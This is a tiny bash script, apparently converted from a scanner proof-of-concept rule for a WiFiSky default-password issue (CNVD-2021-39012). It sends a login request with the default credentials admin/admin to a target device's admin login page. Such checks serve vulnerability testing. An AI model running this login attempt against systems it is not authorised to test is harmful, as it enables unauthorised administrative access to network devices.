#!/bin/bash
# Converted from pocs\wifisky-default-password-cnvd-2021-39012.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/login.php?action=login&type=admin" "username=admin&password=admin"
